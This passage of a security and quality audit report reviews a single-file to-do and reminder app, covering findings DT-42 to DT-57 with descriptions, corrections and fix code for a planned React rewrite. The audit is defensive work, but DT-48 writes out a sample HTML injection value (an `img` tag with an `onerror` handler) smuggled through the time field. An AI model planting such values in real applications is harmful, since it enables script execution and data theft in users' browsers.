```js
const chain=(id,fn)=>{qs[id]=(qs[id]||Promise.resolve()).then(fn).catch(e=>flash(failMsg(e)))};
```

**Description.** `qs` is a plain object literal (`const qs={}`, L210) used as a per-task promise-chain map keyed by the raw task id. For an id naming an `Object.prototype` member, `qs[id]` resolves to an inherited value — `Object` for `'constructor'`, a function for `'toString'`/`'valueOf'` — which is truthy, so the `||Promise.resolve()` fallback never engages and `.then` is not a function. The TypeError is thrown synchronously while evaluating the right-hand side, before any assignment, so it propagates out of `chain()`, out of `persist()` (L214) and out of whichever of `save()`/`toggle()`/`del()` called it. Nothing is ever written to the prototype, so this is a denial of service, not pollution.

**Impact.** That one task becomes permanently unresponsive to done/edit/delete with no error shown, and the throw aborts the rest of the handler so the toast and the following render never run.

**Correction.** CWE-1321 (prototype pollution) is the wrong mapping — the throw precedes the assignment, so no prototype write occurs. The path is also reachable only in `mode==='db'` (L214), meaning the precondition is an adversary who can already write documents into the victim's own collection; such an adversary can corrupt the data directly, so one dead row is the lesser outcome. The same bare-object lookup is not isolated: `CATS`/`REP`/`REM` (L171-174) are read the same way inside `norm()` at L185, so `cat:'constructor'` passes validation and later renders function source into the row chip (L280) and the panel.

**Remediation.** Use `const qs=new Map()`, and give the validator maps the same treatment so they cannot bless inherited members.

```js
const qs=new Map();
const chain=(id,fn)=>{qs.set(id,(qs.get(id)||Promise.resolve()).then(fn).catch(e=>flash(failMsg(e))))};
// and in norm(): cat:Object.prototype.hasOwnProperty.call(CATS,d.cat)?d.cat:'work'
```

**Rewrite note.** Postgres `uuid` primary keys (`default gen_random_uuid()`) make a `constructor` id impossible, and `Map` is the right default for any key that comes from data. Note that uuid PKs do nothing for the `CATS`/`REP`/`REM` case — enforce those as Postgres enums or a zod `z.enum`, which ports the check rather than the bug.

**Merged from** (2 raw reports): `chain()` indexes a bare object by document id; Prototype-inherited task id makes `qs[id]` throw.

---

#### DT-42 — `list-style:none` strips list semantics in WebKit with no `role="list"` fallback

| | |
|---|---|
| **Severity** | Low |
| **Category** | a11y |
| **WCAG** | 1.3.1 Info and Relationships (A) |
| **Location** | `src/index.html:89` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```css
.grp ul{list-style:none;margin:0;padding:0;border-top:1.5px solid var(--ink)}
```

**Description.** WebKit drops the list role from a `<ul>` whose computed `list-style-type` is `none` unless an explicit `role="list"` overrides it. The grouped task lists built at L281 are exactly that case, and `grep -n 'role='` across the file returns a single hit — the progressbar at L73 — so no `role="list"` exists anywhere.

**Impact.** VoiceOver stops announcing the item count and offers no list navigation; the task list reads as undifferentiated prose. Rows keep their own accessible names (the `.chk` button at L280 has `aria-label="Done: …"`), so only structure is lost, and only in WebKit.

**Remediation.** Add `role="list"` to the generated `<ul>`. Sequence this with DT-10: if that fix gives the `<li>` an overriding role, `role="listitem"` must be added at the same time or the list will report as empty.

**Rewrite note.** The same CSS reset ships with every Tailwind and normalize baseline, so the bug arrives with the stylesheet. Put `role="list"` on one list component and use it everywhere; no eslint a11y rule catches this, so back it with an axe assertion in the test suite.

---

#### DT-43 — The Date field's accessible name is silently mutated to "Starts" by rewriting a text node

| | |
|---|---|
| **Severity** | Low |
| **Category** | a11y |
| **WCAG** | 3.3.2 Labels or Instructions (A); 1.3.1 Info and Relationships (A) |
| **Location** | `src/index.html:415` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
$('#panel').addEventListener('change',e=>{if(e.target.name==='t_repeat'){const l=$('#form [name=t_date]')?.parentElement;if(l)l.firstChild.textContent=e.target.value==='once'?'Date':'Starts'}});
```

**Description.** A change event on the Repeats select rewrites the leading text node of a different control's wrapping `<label>` (rendered at L303). The semantic shift is real — a one-off due date versus the start of a recurring series — but nothing is announced; the file's only live regions are `#toasts` (L159) and the `role=status` flash (L339), neither of which is used here. The handler is also fragile: `l.firstChild` assumes the label's first node stays a text node, so any markup added before the text silently retargets the mutation.

**Impact.** A screen-reader user who has already passed the Date field never learns its name changed, and the due-date versus series-start distinction is lost.

**Correction.** WCAG 4.1.3 Status Messages is a stretch — this is a label change, not content announced without focus. 3.3.2 is the solid citation, with 1.3.1 as the second.

**Remediation.** Prefer a static label plus a helper line that explains what the date means for the selected repeat rule; if the label must change, derive it from state rather than patching a text node and announce the change politely.

**Rewrite note.** In React the label becomes `{repeat === 'once' ? 'Date' : 'Starts'}`, which removes the DOM surgery but not the silence. Ship the static-label-plus-helper-text version instead, so there is nothing to announce.

---

#### DT-44 — The panel's section labels are non-heading `<p>` elements, and the group `<h3>` carries a changing count

| | |
|---|---|
| **Severity** | Low |
| **Category** | a11y |
| **WCAG** | 1.3.1 Info and Relationships (A); 2.4.6 Headings and Labels (AA) |
| **Location** | `src/index.html:281` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
<section class="grp"><h3>${n}<span>${g.filter(t=>isDone(t,view)).length} of ${g.length} done</span></h3>
```

**Description.** Inside the detail panel the visual section labels are `<p class="sec">Title</p>` (L292) and `<p class="sec">Details</p>` (L294), styled as headings by CSS at L109 but carrying no heading semantics, so the panel's only heading is the task `<h2>` and heading navigation skips its internal structure. Separately, the group `<h3>` at L281 embeds the progress count in the heading text, so heading-navigation announcements carry a number that changes as tasks are ticked off.

**Impact.** Heading navigation — the primary skim mechanism for screen-reader users — omits the panel's structure and yields noisy group labels.

**Correction.** The original claim that the name computes to a run-together `'Morning2 of 3 done'` does not hold as stated. L88 is `.grp h3{display:flex;justify-content:space-between;…}`, so the `<span>` is a blockified flex item and accessible-name computation inserts separation at that boundary in Blink; the run-together name is an engine-dependent risk, not a deterministic defect. The `<p class="sec">` markup is the part worth fixing; the heading-count point is closer to a nit.

**Remediation.** Use real heading elements for the panel's section labels, and move the progress count out of the `<h3>` into a sibling element rather than reaching for `aria-describedby`.

**Rewrite note.** JSX strips whitespace between elements, so `<h3>{name}<span>{count}</span></h3>` reproduces the concatenation hazard wherever flex blockification does not save it. Keep counts outside headings and assert computed accessible names in tests rather than eyeballing markup.

---

#### DT-45 — `fromYmd` applies the legacy two-digit-year mapping, stranding a task on an unreachable day

| | |
|---|---|
| **Severity** | Low |
| **Category** | correctness |
| **CWE** | CWE-1024: Comparison of Incompatible Types |
| **Location** | `src/index.html:166` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
const fromYmd=s=>{const[y,m,d]=s.split('-').map(Number);return new Date(y,m-1,d)};
```

**Description.** The multi-argument `Date` constructor maps `0 <= y <= 99` to 19xx, so `'0025-03-14'` yields 1925-03-14. `norm()`'s `/^\d{4}-\d\d-\d\d$/` (L185) accepts the string, and the edit path at L254 is a bare `Object.assign(t,v)` that never runs `norm()` at all, so the stored date stays `'0025-03-14'` while every computation through `fromYmd` — the relative-day diff (L265), the weekday predicate (L186), the header labels (L267-268) — runs in 1925. Navigating with `addDays(view,±1)` (L386-387) round-trips through `fromYmd`→`ymd` and returns `'1925-03-15'`, so `view` leaves the `0025` namespace permanently.

**Impact.** A mistyped year creates a record the user can no longer reach by date navigation, while the header shows a date 1900 years away.

**Correction.** "Unrecoverable" overstates it. While the task is still `sel` the detail panel renders it and Delete (L296) works, and a `daily`/`weekdays` repeat makes `t.date<=day` true everywhere so it appears on every day rather than none. The stranding is exact only for `repeat:'once'` once the selection is lost.

**Remediation.** Build the date explicitly and bound the year at validation time — in `norm()` *and* in the `save()` edit path at L254, which bypasses `norm()` entirely.

```js
const fromYmd=s=>{const[y,m,d]=s.split('-').map(Number);const dt=new Date(0);dt.setFullYear(y,m-1,d);dt.setHours(0,0,0,0);return dt};
```

**Rewrite note.** `new Date(y,m,d)` carries the same legacy behaviour into the rewrite, so use Temporal or date-fns with explicit calendar semantics over Postgres `date` columns, and add a CHECK plus a zod year bound. This belongs in the date-helper unit tests (DT-37).

---

#### DT-46 — The sample day fires real reminders and writes ledger keys for tasks the user never created

| | |
|---|---|
| **Severity** | Low |
| **Category** | correctness |
| **Location** | `src/index.html:235` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
function loaded(){if(!tasks.length&&!LS('dt.nosample')){preview=true;tasks=sample();sel=null}tick()}
```

**Description.** `loaded()` installs the eight sample tasks and calls `tick()` on the same line, and `tick()` (L313) has no notion of `preview`: it iterates `dayTasks(today)` and at L320 fires on `nm>=at&&nm-at<=15`, then writes the key into `dt.fired.<today>`. Every sample carries today's date and a real `remind` value (L198-205), so any whose window is open produces a toast, a chime and — with permission already granted — a real OS notification. `notify()` (L326-328) is likewise ungated.

**Impact.** Unsolicited desktop notifications for fabricated work items such as "Team stand-up" on a first run, which a user can reasonably mistake for something real, plus `dt.fired` entries for tasks the app says are not saved.

**Correction.** Sample index 4 is not evidence of the bug — its own details text says it is "timed to pop up in about two minutes so you can see a reminder", so that firing is deliberate. The defect is the other seven, plus the unconditional ledger write at L320.

**Remediation.** Add a per-task demo flag so delivery is suppressed for the seven fabricated items while the intentional demo reminder survives, and skip the `LSset('dt.fired.'+today,…)` write for any preview task. Doing the latter makes the key-migration loop in `keepSample()` (L241) dead code — a useful confirmation the fix landed in the right place.

**Rewrite note.** Seed data indistinguishable from real data at the delivery layer is a design decision that ports. Either seed onboarding examples as real rows the user owns, or mark demo state explicitly and check it in the delivery path; with server-side push (DT-36) the rule is simply never to create push-eligible rows for a client-side preview.

---

#### DT-47 — Selecting a task from the tray menu does not clear `confirmDel`, so the delete confirmation retargets

| | |
|---|---|
| **Severity** | Low |
| **Category** | correctness |
| **CWE** | CWE-367: Time-of-check Time-of-use Race Condition |
| **Location** | `src/index.html:385` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

```js
menu:[...left.slice(0,6).map(t=>({label:`${fmtT(t.time)}   ${t.title}`.slice(0,60),click:()=>{view=today;sel=t.id;editing=null;render();desk.window.show().catch(()=>{})}})),
```

**Description.** Every other path that changes `sel` also resets `confirmDel` — the list click handler (L400), panel close (L405), the "Keep it" button (L410) and `del()` itself (L257). The tray closure sets `sel=t.id` and re-renders without touching it. `renderPanel()` returns early only when `editing` is set (L290), which it is not here, so the panel re-emits the confirm block at L295 with the flag still true, and `data-a="delyes"` at L411 calls `del(sel)` against the newly selected task.

**Impact.** A destructive confirmation appears pre-armed against a task the user did not choose to delete; one further click destroys it.

**Correction.** The cancel handler at L412 does *not* reset `confirmDel` — it is harmless only because `openNew()` (L247) and `openEdit()` (L248) cleared the flag before the form opened. Note also that the confirm text interpolates `esc(t.title)`, so the prompt does name the newly selected task rather than being silently mislabelled.

**Remediation.** Replace the boolean with `confirmingDeleteId` so the state is meaningless once the selection changes, rather than patching the one closure.

**Rewrite note.** The Electron tray goes away and React makes the fix structural. Apply the same rule — key confirm/modal state to the entity id, never to a boolean paired with a separately-held selection — everywhere in the new app.

---

#### DT-48 — `fmtT(t.time)` is interpolated unescaped into the details panel

| | |
|---|---|
| **Severity** | Low |
| **Category** | dom-xss |
| **CWE** | CWE-79: Improper Neutralization of Input During Web Page Generation |
| **Location** | `src/index.html:293` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

```js
<dl class="meta"><div><dt>Time</dt><dd>${fmtT(t.time)}</dd></div>
```

**Description.** `fmtT(t.time)` is interpolated raw here and `hm(t.time)` is interpolated raw at L279-280 (`<b>${a}</b>`), while the toast at L332 renders the identical call as `esc(fmtT(t.time))` — an inconsistency, not a decision. The sink is genuinely live: `hm()` at L190 coerces the hour with `let h=+s.slice(0,2)` and then builds a template string whose minute half is a bare `s.slice(3)`, so a non-numeric prefix coerces `h` to 12 and **`s.slice(3)` is returned verbatim**, meaning a `time` of `xx:<img src=x onerror=…>` renders as markup into `innerHTML`.

**Impact.** Script execution in the app's origin, with read access to the whole plaintext corpus in localStorage — if such a value can reach the panel.

**Correction.** "A crafted record" is not a path: every load path re-normalises (L220, L228, L234), so a malicious `time` persisted remotely is scrubbed on read. The only live route is an in-session edit through `save()`'s `norm()`-bypassing `Object.assign` (L254) on a user agent with no native `type="time"` widget, and it does not survive reload. Not demonstrably reachable today.

**Remediation.** Wrap both interpolations in `esc()` so the escaping contract holds independently of `norm()`, and stop `hm()` returning an unvalidated slice.

**Rewrite note.** JSX escapes interpolated text by construction, so the class disappears provided `dangerouslySetInnerHTML` is never used — make `react/no-danger` an error and keep Trusted Types reachable in the CSP (DT-35). The `hm()` lesson still applies: a formatter that passes a slice of unvalidated input through is latent risk wherever its output feeds a non-JSX sink such as a push notification body (cf. DT-53).

---

#### DT-49 — `norm()` applies no size budget, so every render and tray sync is O(corpus)

| | |
|---|---|
| **Severity** | Low |
| **Category** | dos |
| **CWE** | CWE-770: Allocation of Resources Without Limits or Throttling |
| **Location** | `src/index.html:185` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
done:Array.isArray(d.done)?d.done.filter(x=>typeof x==='string'):[]
```

**Description.** The form caps typed input with `maxlength="120"` (L301) and `maxlength="2000"` (L302), but `norm()` enforces nothing — records arriving from the db (L228), `dt.cache` (L220) or `dt.tasks` (L234) keep whatever size they have. `done` is the worst case: both write paths cap it at 60 (L211, L239) while the read path does not, so an oversized array survives and `isDone` (L187) does an O(n) `includes` per task per render. There is no cap on record count anywhere.

**Impact.** A self-renewing main-thread stall on every navigation click and on every minute boundary, and the amplifier that makes the other availability findings reachable at scale.

**Correction.** The `isDone` call sites are L239, L264, L274, L279, L281, L290, L318, L323, L334 and L381 — L318 and L334 are missing from the original list and L272 does not call it. The only realistic source of an oversized `done` array is a crafted record, since both of the app's own write paths cap at 60; accumulation alone cannot produce one, which supports the low rating.

**Remediation.** Apply the write-path budgets on read: truncate `title`/`details`/`id` to sane maxima in `norm()` and bound `done`. Do not replicate `slice(-60)` — DT-34 shows insertion-order truncation is itself the bug, so reject or sort-and-keep-most-recent instead. The practical record cap is per-day, since `dayTasks` already filters by day.

**Rewrite note.** The client still renders whatever the API returns, so budgets stay necessary. Enforce lengths with Postgres `varchar(n)`/CHECK constraints *and* the shared zod schema, date-range or paginate the task query, and normalise `done` into its own table (DT-34) so the per-render `includes` becomes an indexed lookup.

**Merged from** (2 raw reports): `norm()` caps `done[]` on write but not on read; `norm()` applies no length budget to title, details or id.

---

#### DT-50 — Every local-mode mutation re-serialises the whole corpus, and `render()` has no coalescing

| | |
|---|---|
| **Severity** | Low |
| **Category** | dos |
| **CWE** | CWE-1050: Excessive Platform Resource Consumption within a Loop |
| **Location** | `src/index.html:214` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

```js
function persist(t){if(preview)return;if(mode==='db')chain(t.id,()=>col.doc(t.id).set(body(t)));else LSset('dt.tasks',tasks)}
```

**Description.** On the db arm `persist()`/`unpersist()` write exactly one document, scoped by `t.id` and shrunk by `body()`. On the local arm they discard `t` entirely and push the whole `tasks` array through `LSset` (L172: `JSON.stringify` plus a synchronous `setItem`). Separately, `render()` is called unconditionally from a dozen sites (L220, L222, L231-233, L237, L241, L256, L257, L324, L385-387, L400) with no rAF batching, microtask coalescing or dirty flag; each call runs `dayTasks()` — a filter plus an O(n log n) sort over the whole corpus — and rebuilds `#list.innerHTML` from scratch, including once per db snapshot at L231.

**Impact.** Each checkbox toggle blocks the main thread for the full serialise-and-write duration, and a burst of snapshots produces a burst of full re-renders. Negligible at ten tasks; user-visible well before the corpus is large.

**Correction.** The 15-second interval is not a 15-second re-render: `tick()` guards with `if(nm!==lastMin)` at L324, so it repaints once a minute. The substance holds.

**Remediation.** Write only the changed record (or debounce the whole-corpus write), and coalesce `render()` through `requestAnimationFrame` behind a dirty flag so N state changes in one turn produce one paint.

**Rewrite note.** React batches updates and PostgREST updates a single row, so both halves go away — keep it that way by updating rows individually and letting the React Query cache be the single list source, so a realtime event patches one row rather than replacing the array. If an offline mirror is kept it must be incremental (IndexedDB); a localStorage JSON blob re-carries this finding verbatim.

**Merged from** (2 raw reports): `persist()` ignores its task argument and rewrites the entire corpus; `render()` has no coalescing and is driven by every db snapshot.

---

#### DT-51 — A static page cannot set `frame-ancestors` or `X-Frame-Options`, leaving plain-static deployments framable

| | |
|---|---|
| **Severity** | Low |
| **Category** | headers |
| **CWE** | CWE-1021: Improper Restriction of Rendered UI Layers or Frames |
| **Location** | `src/index.html:1` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```html
<!DOCTYPE html>
```

**Description.** `scripts/serve.mjs` sets `X-Frame-Options: DENY` and puts `frame-ancestors 'none'` in its compat CSP, so the project has correctly identified that this page should not be framable — but neither control can be expressed from inside the HTML: `X-Frame-Options` is header-only and `frame-ancestors` is ignored in a `<meta>` CSP. A plain static deployment therefore ships framable.

**Attack path.** Victim visits an attacker page that frames the app and overlays bait over the delete flow.

**Impact.** Deployment hardening. In practice: a blind three-click sequence against unpredictable geometry that destroys at most one arbitrary task, with no read access.

**Correction.** The attack narrative is **withdrawn**. "Two baited clicks over a predictably positioned Delete" does not hold: `del()` takes `sel` (L411), and `sel` starts `null` (L183), so `renderPanel()` shows the "Pick a task" empty state. The attacker needs a third, *earlier* click landing on a task row whose position depends on the victim's own task count and time-grouping (L278–281) — unknowable cross-origin. The Delete button's y-position is likewise variable: it sits below the title and details block, whose height depends on the task's text.

**Remediation.** Serve the headers from the deployment — with an explicit exception.

```
Content-Security-Policy: frame-ancestors 'none'
X-Frame-Options: DENY
```

**This applies to a standalone or Next.js deployment only.** The Artifacts build is itself framed by claude.ai, so applying `frame-ancestors 'none'` there breaks the app. The "require a deliberate gesture for delete" suggestion is defensible on usability grounds but should not be sold as clickjacking defence — the real obstacle is already geometry, not click count.

**Rewrite note.** Next.js can set the header but does not by default, so "framable" survives unless configured. Add `frame-ancestors 'none'` to the CSP in `next.config.js` headers (DT-35) plus `X-Frame-Options: DENY` for older agents, and keep the destructive action behind an AlertDialog with the safe option focused (DT-04).

---

#### DT-52 — Locale, clock format and the work week are all hardcoded, and the list and the edit form display the same time two different ways

| | |
|---|---|
| **Severity** | Low |
| **Category** | i18n |
| **Location** | `src/index.html:186` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
const onDay=(t,day)=>t.repeat==='once'?t.date===day:t.date<=day&&(t.repeat==='daily'||fromYmd(day).getDay()%6!==0);
```

**Description.** Three hardcoded Western assumptions in the date layer.

1. `getDay()%6!==0` is the **entire definition of "weekdays"** — `getDay()` returns 0 for Sunday and 6 for Saturday, both giving 0 under `%6`, while Mon–Fri give 1–5. An uncommented trick that bakes in a Mon–Fri work week, with no configuration for the Sun–Thu or Fri–Sat weeks used across much of the Middle East and South Asia (`grep` finds no work-week config anywhere).
2. Dates are pinned to `en-GB` at L267–268 regardless of the user's actual locale.
3. Times are formatted 12-hour am/pm arithmetically with no locale involvement (`hm()`, L190), while the edit form uses `<input type="time">`, which the UA renders **per the user's own locale** — so a 24-hour-locale user sees `3:30 pm` in the list and `15:30` in the editor for the same task.

**Attack path.** None required.

**Impact.** The 12h/24h mismatch between the list and the editor is the most universally visible of the three, and a real source of mis-set reminders in a scheduling app. The work-week assumption is wrong for users outside a Mon–Fri week, with no escape hatch.

**Correction.** The original's "wrong repeat behaviour for a large share of users" over-states it: only the "Weekdays" repeat option is affected, and only for users whose work week is not Mon–Fri. `once` and `daily` are unaffected.

**Remediation.** Make the work week a stored setting rather than a modulo trick, and format times through `Intl.DateTimeFormat` so the list matches the input.

```js
const WORKDAYS = new Set(prefs.workWeek ?? [1,2,3,4,5]);
const onDay=(t,day)=>t.repeat==='once'?t.date===day
  :t.date<=day&&(t.repeat==='daily'||WORKDAYS.has(fromYmd(day).getDay()));
const fmtT = s => new Intl.DateTimeFormat(prefs.locale,{hour:'numeric',minute:'2-digit'}).format(toDate(s));
```

**Rewrite note.** These assumptions live in the logic being ported, and the rewrite makes one sharper: **with server-side reminder delivery (DT-36) the user's IANA timezone must be stored on the profile row**, because the server has no browser offset to read. Store `timezone`, `locale`, `hour_cycle` and `work_week` as profile columns; format with `Intl.DateTimeFormat` on both server and client from those values; express the repeat rule as data (an RFC-5545 RRULE or an explicit weekday set) rather than as arithmetic on `getDay()`. Decide at migration time what an existing stored `weekdays` task means, or ported rows will silently change meaning.

**Merged from** (2 raw reports): i18n ×2.

---

#### DT-53 — Raw task title and details are passed into the OS notification body and native tray labels without neutralising control syntax

| | |
|---|---|
| **Severity** | Low |
| **Category** | notification-integrity |
| **CWE** | CWE-150: Improper Neutralization of Escape, Meta, or Control Sequences |
| **Location** | `src/index.html:328` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
if(desk&&desk.notification&&notifOK)desk.notification.show({body:`${kind} · ${fmtT(t.time)}\n${t.title}${t.details?'\n'+t.details:''}`.slice(0,300)}).catch(()=>{});
```

**Description.** `norm()` constrains `title` and `details` with `String()` only — no length cap, no charset restriction, no control-character stripping — and both reach two non-HTML sinks verbatim.

1. The notification body is built by concatenation with `\n` as a **structural separator**, and the injected fields are not sanitised for that separator, so a title containing newlines can forge additional lines in a message rendered outside the browser with the host desktop app's identity attached. No `title` field is passed at all; everything is folded into `body`, and `.slice(0,300)` is applied to the whole composed string.
2. The tray menu label at L385 is a native Electron `MenuItem.label`, where `&` is a mnemonic marker on Windows and Linux, control characters pass through, and `.slice(0,60)` operates on UTF-16 code units and can emit a lone surrogate.

**Attack path.** Requires a crafted title in the user's own store — and there is no import, share or paste-in path in this file, so in practice the user typed it themselves.

**Impact.** Native-surface correctness rather than cross-user spoofing. **The mnemonic half is the one most likely to be hit by accident**: an ordinary title such as "Email R&D" produces an underlined D and an accelerator binding in the tray menu with no attacker at all.

**Correction.** No factual correction. The scoping note above should be read as part of the finding: this is robustness, not one user spoofing another.

**Remediation.**

```js
const clean = s => String(s).replace(/[\r\n\u0000-\u001f\u007f‪-‮⁦-⁩]/g,' ');
const cut   = (s,n) => [...s].slice(0,n).join('');          // code points, no lone surrogates
desk.notification.show({ title: clean(t.title), body: cut(clean(t.details||''),300) });
const label = cut(clean(`${fmtT(t.time)}   ${t.title}`).replace(/&/g,'&&'), 60);   // double & for the mnemonic
```

**Rewrite note.** The Electron tray half is obviated, **but the notification half is not**: a Web Push `showNotification({title, body})` has the same problem if user text is concatenated into a structured string. Pass user text only in its own field, never as part of a composed multi-line body; strip control characters at the schema boundary (a zod `.transform()`); truncate on code-point or grapheme boundaries.

**Merged from** (3 raw reports): notification-spoofing, ui-integrity, dom-xss.

---

#### DT-54 — Permission state is probed once and never re-checked, and the hint claims desktop delivery based on capability existence

| | |
|---|---|
| **Severity** | Low |
| **Category** | ops |
| **CWE** | CWE-390: Detection of Error Condition Without Action |
| **Location** | `src/index.html:359` |
| **Status** | DISPUTED |
| **Rewrite class** | CARRIES |

```js
let st={};try{st=await desk.permissions.state()}catch(e){}
```

**Description.** Three related gaps.

1. The defensive `let st={}` is defeated on the same line: if `state()` **resolves** to `null`/`undefined` rather than rejecting, `st` becomes that value and the catch never runs, so `applyPerms` (L364, `perm=st.notifications||'unavailable'`) throws, `setupDesktop()` rejects, and `renderSys()` at L362 never runs. `#sys` (L59) has no other writer, so **the permission UI is absent for the whole session** — and `boot()` calls `setupDesktop()` without `await` or `.catch` (L221), so the rejection is unhandled and invisible.
2. The form hint at L306 branches on `desk&&desk.notification` — the mere existence of the capability — never on `notifOK`, so it promises ", as desktop notifications too" even when permission is `denied` or `unavailable`.
3. Nothing ever re-checks a permission revoked after load: `applyPerms` is reached only from L360, L365 and L419, and the only `visibilitychange` listener (L426) calls `tick()`. Two user-initiated actions also fail completely silently (`catch(err){}` at L419 and L421), unlike their siblings at L365 and L420 which call `flash()`.

**Attack path.** None required; revoking notification permission is enough.

**Impact.** The user relies on a reminder that will not be delivered. For a planner holding meetings and medication reminders, a false "reminders are on" is the failure that matters most.

**Correction.** The original title's claim — "a failed probe is reported to the user as *reminders work*" — is **not accurate and is withdrawn**. On rejection `perm` becomes `'unavailable'` and `renderSys` falls through to "Reminders pop up in this window" (L372), which is **literally true**: `notify()` (L327) always calls `popup()` regardless of permission, so in-window toasts do fire. The genuine defects are the three above; **the only place the app actually misrepresents delivery is the L306 hint.**

**Remediation.** Lead with the null-resolution fix — a thrown TypeError there silently disables all permission UI for the session, which is worse than any wording issue.

```js
applyPerms(st||{});                               // or: perm=(st&&st.notifications)||'unavailable'
// L306 hint: branch on notifOK, not on capability existence
${notifOK?', as desktop notifications too':'. Add it to your desktop to get them as system notifications'}
// L426: the listener already exists — one line
document.addEventListener('visibilitychange',()=>{if(!document.hidden){tick();recheckPerms()}});
// L419/L421: give the handlers a user-visible failure message
```

**Rewrite note.** The browser equivalent is `Notification.permission` plus `PushManager.getSubscription()`, and both go stale the same way. Re-read `Notification.permission` on focus/visibilitychange, verify the stored subscription against `getSubscription()` on each load, prune 404/410 subscriptions server-side, and **derive the UI's "reminders are on" claim from the verified subscription, never from feature detection.**

**Merged from** (4 raw reports): correctness ×3, ops.

---

#### DT-55 — In a plain static deployment the app never uses the Notification API and tells every user to "Open in the Claude desktop app"

| | |
|---|---|
| **Severity** | Low |
| **Category** | ops |
| **Location** | `src/index.html:375` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

```js
else h=`<span class="pill">${I.desk}Open in the Claude desktop app to add it to your desktop</span>`;
```

**Description.** Outside the Artifacts runtime `window.claude` is undefined, so `use()` (L217) returns `Promise.resolve(null)`, `desk` stays `null` and `installState` stays at its L183 initial value `'unavailable'`. `renderSys()` (L366–377) therefore falls through to this branch for **every** user of a plain static deployment. `grep` for `Notification` over the file returns only the pill text at L371 — the standard Notification/PushManager API is never referenced.

**Attack path.** None required.

**Impact.** A dead-end instruction for every non-Artifacts user. The product's headline out-of-tab delivery is absent in the deployment mode a static HTML file most invites.

**Correction.** Reminders are **not** absent in static mode — `tick()` and `popup()` still fire the in-page toast and the chime, and the "Test pop-up" button at L376 still works. What is absent is any *out-of-tab* delivery, and the advice given is unactionable.

**Remediation.** Feature-detect the standard Notification API and use it when the host capability is absent; render a branch appropriate to a plain web deployment.

```js
if(!desk && 'Notification' in window){
  h = Notification.permission==='granted' ? pill('Pop-up reminders on')
    : Notification.permission==='denied'  ? pill('Notifications are off')
    : `<button class="btn ghost" data-s="webperm">Turn on reminders</button>`;
}
```

**Rewrite note.** A Next.js app **is** a plain web deployment, so the Claude-desktop branch disappears entirely. Replace it with the standard flow: feature-detect `Notification`/`PushManager`, request permission from a real user gesture, and render honest states for unsupported / denied / granted-but-unsubscribed. Add a web app manifest so the browser's install affordance is available. Note the underlying gap — no system-level notification path — is DT-36, and **that one carries**.

---

#### DT-56 — Task content is published to surfaces outside the app window with no sensitivity control

| | |
|---|---|
| **Severity** | Low |
| **Category** | privacy |
| **CWE** | CWE-359: Exposure of Private Personal Information to an Unauthorized Actor |
| **Location** | `src/index.html:328` |
| **Status** | CONFIRMED |
| **Rewrite class** | NEW-RISK |

```js
if(desk&&desk.notification&&notifOK)desk.notification.show({body:`${kind} · ${fmtT(t.time)}\n${t.title}${t.details?'\n'+t.details:''}`.slice(0,300)}).catch(()=>{});
```

**Description.** Four egress surfaces carry task content outside the window, and the app has no concept that any task might be more sensitive than another: `norm()` defines nine fields and none is a privacy flag, and the four categories at L171 (including `health`) are presentational only.

1. **OS notification body** (L328) carries up to 300 characters of title *and* details — and the UI actively solicits sensitive content there, since the textarea placeholder reads "Notes, steps, links or people involved" (L302).
2. **Tray menu** (L385) publishes up to six undone task titles as a persistent, always-mounted OS surface that does not expire and is reachable without focusing the app. It is refreshed on every render via `syncDesktop` (L285).
3. **Dock badge and tray title** (L383–384) publish a remaining-task count — count only, no text, verified.
4. **Toasts** are rendered into an `aria-live="assertive"` region (L159) with `role="alert"` (L331), carrying the full title and the full details (L332). `details` is visually clipped to two lines by `-webkit-line-clamp` (L151) but is **read in full** by assistive technology.

**Attack path.** Shoulder-surfer, screen-share viewer, or anyone within earshot. No technical attack required.

**Impact.** Private calendar content — names, links, health or employment notes — disclosed to anyone with line of sight to a locked or shared screen, and on an audio channel to anyone within earshot, with no user control and no off switch short of disabling reminders entirely.

**Correction.** Minor: the original's quoted evidence string was `popup(t,kind);chime();`, which is **line 327**, not 328. The prose relies on L328's `desk.notification.show`, which is quoted correctly above.

**Remediation.** The cheapest combined a11y-and-privacy win is to drop `details` from the toast body entirely — the `-webkit-line-clamp` at L151 shows the author did not intend it to be read in full. The tray menu is the one surface that persists with no expiry and is the easiest to fix.

```js
const hide = prefs.hideContentInNotifications;
desk.notification.show({ title: hide?'Reminder':clean(t.title), body: hide?'A task is due':`${kind} · ${fmtT(t.time)}` });
// tray: publish time + category, not the title
label: cut(`${fmtT(t.time)}   ${CATS[t.cat]}`,60)
```

**Rewrite note.** Moving to Web Push changes this materially: **the payload leaves the user's device and transits a third-party push service** (FCM/Mozilla/Apple). Web Push payloads are end-to-end encrypted to the subscription keys, so the service cannot read them — but only if the payload is actually encrypted, and only the body is protected, not the metadata. Design for it: send an opaque reference (notification id) in the push payload and have the service worker fetch the display text from the API on `push`, so task text never leaves the origin; keep a per-user "hide content on lock screen" preference the server honours; do not log notification bodies server-side.

**Merged from** (6 raw reports): privacy ×6.

---

#### DT-57 — The full task corpus is stored in cleartext `localStorage`, duplicated across two keys, with no export, no delete-all and no code that ever clears it

| | |
|---|---|
| **Severity** | Low |
| **Category** | privacy |
| **CWE** | CWE-312: Cleartext Storage of Sensitive Information |
| **Location** | `src/index.html:230` |
| **Status** | CONFIRMED |
| **Rewrite class** | NEW-RISK |

```js
if(!s.metadata.fromCache){LSset('dt.cache',fresh);if(mode==='loading'){clearTimeout(timer);mode='db';status='Saved to your account';loaded()}}
```

